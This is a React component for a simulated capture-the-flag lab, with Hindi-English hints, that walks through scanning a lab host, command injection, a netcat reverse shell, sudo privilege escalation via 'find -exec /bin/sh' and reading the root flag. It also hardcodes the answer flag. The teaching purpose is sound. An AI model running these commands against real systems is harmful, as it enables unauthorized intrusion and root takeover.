import React, { useEffect, useRef, useState } from 'react';
import { CheckCircle2, Flag, RotateCcw, Terminal, Lightbulb, AlertTriangle } from 'lucide-react';

interface FinalCtfLabProps {
  completed: boolean;
  onComplete: (flag: string) => void;
}

type ShellStage = 'kali' | 'user' | 'root';

interface LogEntry {
  id: number;
  prompt: string;
  cmd: string;
  output: string;
  tone?: 'normal' | 'accent' | 'safe' | 'warn';
}

const FLAG_VALUE = 'FLAG{PRO_HACKER_2027}';

export const FinalCtfLab: React.FC<FinalCtfLabProps> = ({ completed, onComplete }) => {
  const [stage, setStage] = useState<ShellStage>('kali');
  const [scanned, setScanned] = useState(false);
  const [discoveredWeb, setDiscoveredWeb] = useState(false);
  const [checkedSudo, setCheckedSudo] = useState(false);
  const [readRootFlag, setReadRootFlag] = useState(false);

  const [input, setInput] = useState('');
  const [flagInput, setFlagInput] = useState(completed ? FLAG_VALUE : '');
  const [flagFeedback, setFlagFeedback] = useState('');
  const [showHint, setShowHint] = useState(false);
  const [history, setHistory] = useState<LogEntry[]>([
    {
      id: 1,
      prompt: 'system',
      cmd: 'Briefing — Target: megacorp-prod (10.10.99.7)',
      output:
        'Objective: Pehle Nmap scan karo, phir web vulnerability se shell lo, aur sudo misconfiguration se root flag capture karo.\nType "help" ya right side ke objective commands par click karo.',
      tone: 'accent',
    },
  ]);

  const scrollRef = useRef<HTMLDivElement>(null);

  useEffect(() => {
    scrollRef.current?.scrollTo({ top: scrollRef.current.scrollHeight, behavior: 'smooth' });
  }, [history]);

  const getPrompt = (s: ShellStage) => {
    if (s === 'root') return 'root@megacorp-prod:/root#';
    if (s === 'user') return 'www-data@megacorp-prod:/var/www$';
    return 'kali@kavach:~$';
  };

  const runCommand = (raw: string) => {
    const cmd = raw.trim();
    if (!cmd) return;

    const currentPrompt = getPrompt(stage);
    const lc = cmd.toLowerCase();
    let out = '';
    let tone: LogEntry['tone'] = 'normal';

    if (lc === 'clear') {
      setHistory([]);
      setInput('');
      return;
    }

    if (lc === 'help') {
      out = [
        'Available CTF commands:',
        '  nmap -sV 10.10.99.7                              — Scan open ports & service versions',
        '  gobuster dir -u http://10.10.99.7:8080           — Find hidden web paths',
        '  curl "http://10.10.99.7:8080/dev-console?cmd=id" — Test command injection',
        '  nc -lvnp 4444 / shell                            — Trigger reverse shell as www-data',
        '  ls, cat, whoami, id, pwd                         — Basic Linux commands',
        '  sudo -l                                          — Check sudo privilege escalation rules',
        '  sudo find . -exec /bin/sh \\; -quit               — Escalate to root via GTFOBins',
        '  cat /root/root.txt                               — Read the final flag (root only)',
      ].join('\n');
    } else if (lc === 'whoami') {
      out = stage === 'root' ? 'root' : stage === 'user' ? 'www-data' : 'kali';
    } else if (lc === 'id') {
      out =
        stage === 'root'
          ? 'uid=0(root) gid=0(root) groups=0(root)'
          : stage === 'user'
            ? 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
            : 'uid=1000(kali) gid=1000(kali) groups=1000(kali),27(sudo)';
    } else if (lc === 'pwd') {
      out = stage === 'root' ? '/root' : stage === 'user' ? '/var/www' : '/home/kali';
    } else if (lc === 'ls' || lc === 'ls -la') {
      if (stage === 'root') {
        out = 'root.txt   .bashrc   .ssh';
      } else if (stage === 'user') {
        out = 'html   app.py   user.txt';
      } else {
        out = 'notes.txt   wordlists';
      }
    } else if (lc === 'cat user.txt' && stage !== 'kali') {
      out = 'USER_TOKEN: megacorp_web_rce_2027  (Nice! Ab `sudo -l` se root escalation check karo.)';
      tone = 'safe';
    } else if (lc === 'cat notes.txt' && stage === 'kali') {
      out = 'Scope IP: 10.10.99.7 (megacorp-prod). Authorized lab target.';
    } else if (lc.startsWith('nmap') && lc.includes('10.10.99.7')) {
      setScanned(true);
      out = [
        'Starting Nmap 7.95 ( https://nmap.org )',
        'Nmap scan report for megacorp-prod (10.10.99.7)',
        'PORT     STATE SERVICE VERSION',
        '22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu',
        '80/tcp   open  http    Apache httpd 2.4.52',
        '8080/tcp open  http    Werkzeug/2.2.2 Python/3.10',
        '',
        'Hint: Port 8080 par Python web app chal rahi hai! Gobuster ya curl try karo.',
      ].join('\n');
      tone = 'accent';
    } else if (
      (lc.startsWith('gobuster') || lc.startsWith('dirb') || lc.includes('robots.txt')) &&
      lc.includes('10.10.99.7')
    ) {
      setDiscoveredWeb(true);
      out = [
        'Scanning http://10.10.99.7:8080 ...',
        '/index.html    (Status: 200)',
        '/robots.txt    (Status: 200) -> Disallow: /dev-console',
        '/dev-console   (Status: 200) -> [Diagnostic cmd executor!]',
        '',
        'Next: curl "http://10.10.99.7:8080/dev-console?cmd=revshell" ya `nc -lvnp 4444` se shell lo.',
      ].join('\n');
      tone = 'accent';
    } else if (
      stage === 'kali' &&
      (lc.includes('/dev-console') || lc.includes('nc -lvnp 4444') || lc === 'shell' || lc.includes('exploit'))
    ) {
      setScanned(true);
      setDiscoveredWeb(true);
      setStage('user');
      out = [
        'Executing command injection on /dev-console ...',
        'listening on [any] 4444 ...',
        'connect to [10.10.14.3] from (UNKNOWN) [10.10.99.7] 51822',
        'Shell landed as www-data@megacorp-prod! Check `ls` or run `sudo -l`.',
      ].join('\n');
      tone = 'safe';
    } else if (lc === 'sudo -l') {
      if (stage === 'kali') {
        out = 'Tum abhi apni Kali machine par ho! Pehle 10.10.99.7 par shell obtain karo.';
        tone = 'warn';
      } else {
        setCheckedSudo(true);
        out = [
          'Matching Defaults entries for www-data on megacorp-prod:',
          '    env_reset, mail_badpass',
          '',
          'User www-data may run the following commands on megacorp-prod:',
          '    (ALL) NOPASSWD: /usr/bin/find',
          '',
          'GTFOBins alert! `/usr/bin/find` ko `-exec /bin/sh \\; -quit` ke saath root mein chalaya ja sakta hai.',
        ].join('\n');
        tone = 'warn';
      }
    } else if (lc.startsWith('sudo find') && (lc.includes('-exec') || lc.includes('/bin/sh') || lc.includes('bash'))) {
      if (stage === 'kali') {
        out = 'Pehle target shell (www-data) par pahuncho.';
        tone = 'warn';
      } else {
        setCheckedSudo(true);
        setStage('root');
        out = 'Escalation successful! # whoami -> root\nAb `cat /root/root.txt` run karo final flag ke liye!';
        tone = 'safe';
      }
    } else if (lc === 'cat /root/root.txt' || (stage === 'root' && lc === 'cat root.txt')) {
      if (stage !== 'root') {
        out = 'cat: /root/root.txt: Permission denied (Requires root privileges!)';
        tone = 'warn';
      } else {
        setReadRootFlag(true);
        out = `================================\n  ${FLAG_VALUE}\n================================\nFlag capture ho gaya! Neeche submit box mein enter karke Final Boss complete karo.`;
        tone = 'safe';
      }
    } else {
      out = `Command simulated nahi mila: "${cmd}". Type "help" ya objective checklist mein command click karo.`;
    }

    setHistory((prev) => [
      ...prev,
      { id: Date.now() + Math.random(), prompt: currentPrompt, cmd, output: out, tone },
    ]);
    setInput('');
  };

  const handleSubmitFlag = (e: React.FormEvent) => {
    e.preventDefault();
    if (flagInput.trim() === FLAG_VALUE) {
      setFlagFeedback('Congratulations! Final Boss CTF solved — FLAG{PRO_HACKER_2027} verified!');
      onComplete(FLAG_VALUE);
    } else {
      setFlagFeedback('Incorrect flag format. Exact flag read karo: root shell se `cat /root/root.txt`.');
    }
  };

  const resetCtf = () => {
    setStage('kali');
    setScanned(false);
    setDiscoveredWeb(false);
    setCheckedSudo(false);
    setReadRootFlag(false);
    setFlagFeedback('');
    setHistory([
      {
        id: Date.now(),
        prompt: 'system',
        cmd: 'Lab reset — Target: 10.10.99.7',
        output: 'Fresh shell ready. Step 1 se start karo: nmap -sV 10.10.99.7',
        tone: 'accent',
      },
    ]);
  };

  const objectives = [
    { done: scanned, label: '1. Port Scan Target', cmd: 'nmap -sV 10.10.99.7' },
    { done: discoveredWeb, label: '2. Discover /dev-console', cmd: 'gobuster dir -u http://10.10.99.7:8080' },
    { done: stage !== 'kali', label: '3. Obtain www-data Shell', cmd: 'nc -lvnp 4444' },
    { done: checkedSudo, label: '4. Audit Sudo Misconfig', cmd: 'sudo -l' },
    { done: stage === 'root', label: '5. Escalate to Root', cmd: 'sudo find . -exec /bin/sh \\; -quit' },
    { done: readRootFlag, label: '6. Read Root Flag', cmd: 'cat /root/root.txt' },
  ];

  return (
    <div className="space-y-5">
      <div className="flex flex-wrap items-center justify-between gap-4 pb-4 border-b border-border-subtle">
        <div>
          <h3 className="text-lg font-semibold text-ink-primary">Mini CTF Final Boss: megacorp-prod (10.10.99.7)</h3>
          <p className="text-sm text-ink-secondary mt-1">
            Full attack chain execute karo: Recon → Web Exploitation → Reverse Shell → Sudo PrivEsc → Capture <code className="text-warn">{FLAG_VALUE}</code>.
          </p>
        </div>
        <div className="flex items-center gap-3">
          {completed && (
            <span className="inline-flex items-center gap-1.5 text-sm font-medium text-safe">
              <CheckCircle2 className="w-4 h-4" /> Boss Cleared
            </span>
          )}
          <button
            type="button"
            onClick={() => setShowHint((h) => !h)}
            className="px-3 py-1.5 text-xs font-medium rounded-md border border-border-strong bg-canvas hover:border-accent text-ink-secondary inline-flex items-center gap-1.5"
          >
            <Lightbulb className="w-3.5 h-3.5" /> {showHint ? 'Hide Hints' : 'Show Hints'}
          </button>
          <button
            type="button"
            onClick={resetCtf}
            className="px-3 py-1.5 text-xs font-medium rounded-md border border-border-strong bg-canvas hover:border-warn text-ink-secondary inline-flex items-center gap-1.5"
          >
            <RotateCcw className="w-3.5 h-3.5" /> Reset
          </button>
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-12 gap-5 items-stretch">
        {/* Terminal Stage */}
        <div className="lg:col-span-8 flex flex-col bg-[#12161E] border border-[#232A36] rounded-lg overflow-hidden min-h-[420px]">
          <div className="px-4 py-2.5 bg-[#1A202B] border-b border-[#283141] flex items-center justify-between text-xs font-mono">
            <span className="flex items-center gap-2 text-slate-300">
              <Terminal className="w-3.5 h-3.5 text-sky-400" />
              Active Session: <strong className={stage === 'root' ? 'text-amber-300' : stage === 'user' ? 'text-emerald-300' : 'text-sky-300'}>{getPrompt(stage)}</strong>
            </span>
            <span className="text-slate-400">Target: 10.10.99.7</span>
          </div>

          <div ref={scrollRef} className="flex-1 p-4 space-y-3 font-mono text-xs overflow-y-auto max-h-[340px]">
            {history.map((entry) => (
              <div key={entry.id} className="space-y-1">
                <div className="flex flex-wrap gap-2">
                  <span className={entry.prompt.includes('root#') ? 'text-amber-400' : entry.prompt === 'system' ? 'text-sky-400' : 'text-emerald-400'}>
                    {entry.prompt}
                  </span>
                  <span className="text-slate-100">{entry.cmd}</span>
                </div>
                <pre
                  className={`whitespace-pre-wrap leading-relaxed pl-0 ${
                    entry.tone === 'safe'
                      ? 'text-emerald-300'
                      : entry.tone === 'warn'
                        ? 'text-amber-300'
                        : entry.tone === 'accent'
                          ? 'text-sky-200'
                          : 'text-slate-300'
                  }`}
                >
                  {entry.output}
                </pre>
              </div>
            ))}
          </div>

          <form
            onSubmit={(e) => {
              e.preventDefault();
              runCommand(input);
            }}
            className="flex items-center gap-2 px-4 py-3 border-t border-[#232A36] bg-[#0D1017]"
          >
            <span className={`font-mono text-xs whitespace-nowrap shrink-0 ${stage === 'root' ? 'text-amber-400' : 'text-emerald-400'}`}>
              {getPrompt(stage)}
            </span>
            <input
              type="text"
              value={input}
              onChange={(e) => setInput(e.target.value)}
              placeholder="Type command (e.g. nmap -sV 10.10.99.7)"
              className="flex-1 bg-transparent font-mono text-xs text-white placeholder:text-slate-500 focus:outline-none"
            />
            <button
              type="submit"
              className="px-3 py-1 bg-sky-500 hover:bg-sky-400 text-slate-950 font-semibold text-xs rounded whitespace-nowrap shrink-0"
            >
              Run
            </button>
          </form>
        </div>

        {/* Objectives Sidebar */}
        <div className="lg:col-span-4 flex flex-col justify-between gap-4 bg-surface border border-border-subtle rounded-lg p-5">
          <div className="space-y-3">
            <div className="text-sm font-semibold text-ink-primary">Mission Objectives</div>
            <div className="space-y-2">
              {objectives.map((obj) => (
                <div
                  key={obj.label}
                  className="p-2.5 rounded-md border border-border-subtle bg-canvas space-y-1.5"
                >
                  <div className={`text-xs font-medium flex items-center gap-2 ${obj.done ? 'text-safe' : 'text-ink-primary'}`}>
                    <CheckCircle2 className={`w-3.5 h-3.5 shrink-0 ${obj.done ? 'text-safe' : 'text-ink-muted'}`} />
                    {obj.label}
                  </div>
                  {showHint && (
                    <button
                      type="button"
                      onClick={() => runCommand(obj.cmd)}
                      className="text-[11px] font-mono text-accent hover:text-accent-hover text-left break-all"
                    >
                      Run: {obj.cmd}
                    </button>
                  )}
                </div>
              ))}
            </div>
          </div>

          <form onSubmit={handleSubmitFlag} className="space-y-2.5 pt-3 border-t border-border-subtle">
            <label className="text-xs font-semibold text-ink-primary flex items-center gap-1.5">
              <Flag className="w-3.5 h-3.5 text-warn" /> Submit Root Flag
            </label>
            <input
              type="text"
              value={flagInput}
              onChange={(e) => setFlagInput(e.target.value)}
              placeholder="FLAG{...}"
              className="w-full px-3 py-2 bg-canvas border border-border-subtle rounded-md font-mono text-xs text-ink-primary focus:border-accent focus:outline-none"
            />
            <button
              type="submit"
              className="w-full py-2 bg-safe hover:opacity-90 text-white font-semibold text-xs rounded-md transition-colors"
            >
              Verify Root Flag
            </button>
            {flagFeedback && (
              <p className={`text-[11px] flex items-start gap-1.5 ${completed ? 'text-safe' : 'text-warn'}`}>
                {completed ? <CheckCircle2 className="w-3.5 h-3.5 shrink-0 mt-0.5" /> : <AlertTriangle className="w-3.5 h-3.5 shrink-0 mt-0.5" />}
                <span>{flagFeedback}</span>
              </p>
            )}
          </form>
        </div>
      </div>
    </div>
  );
};
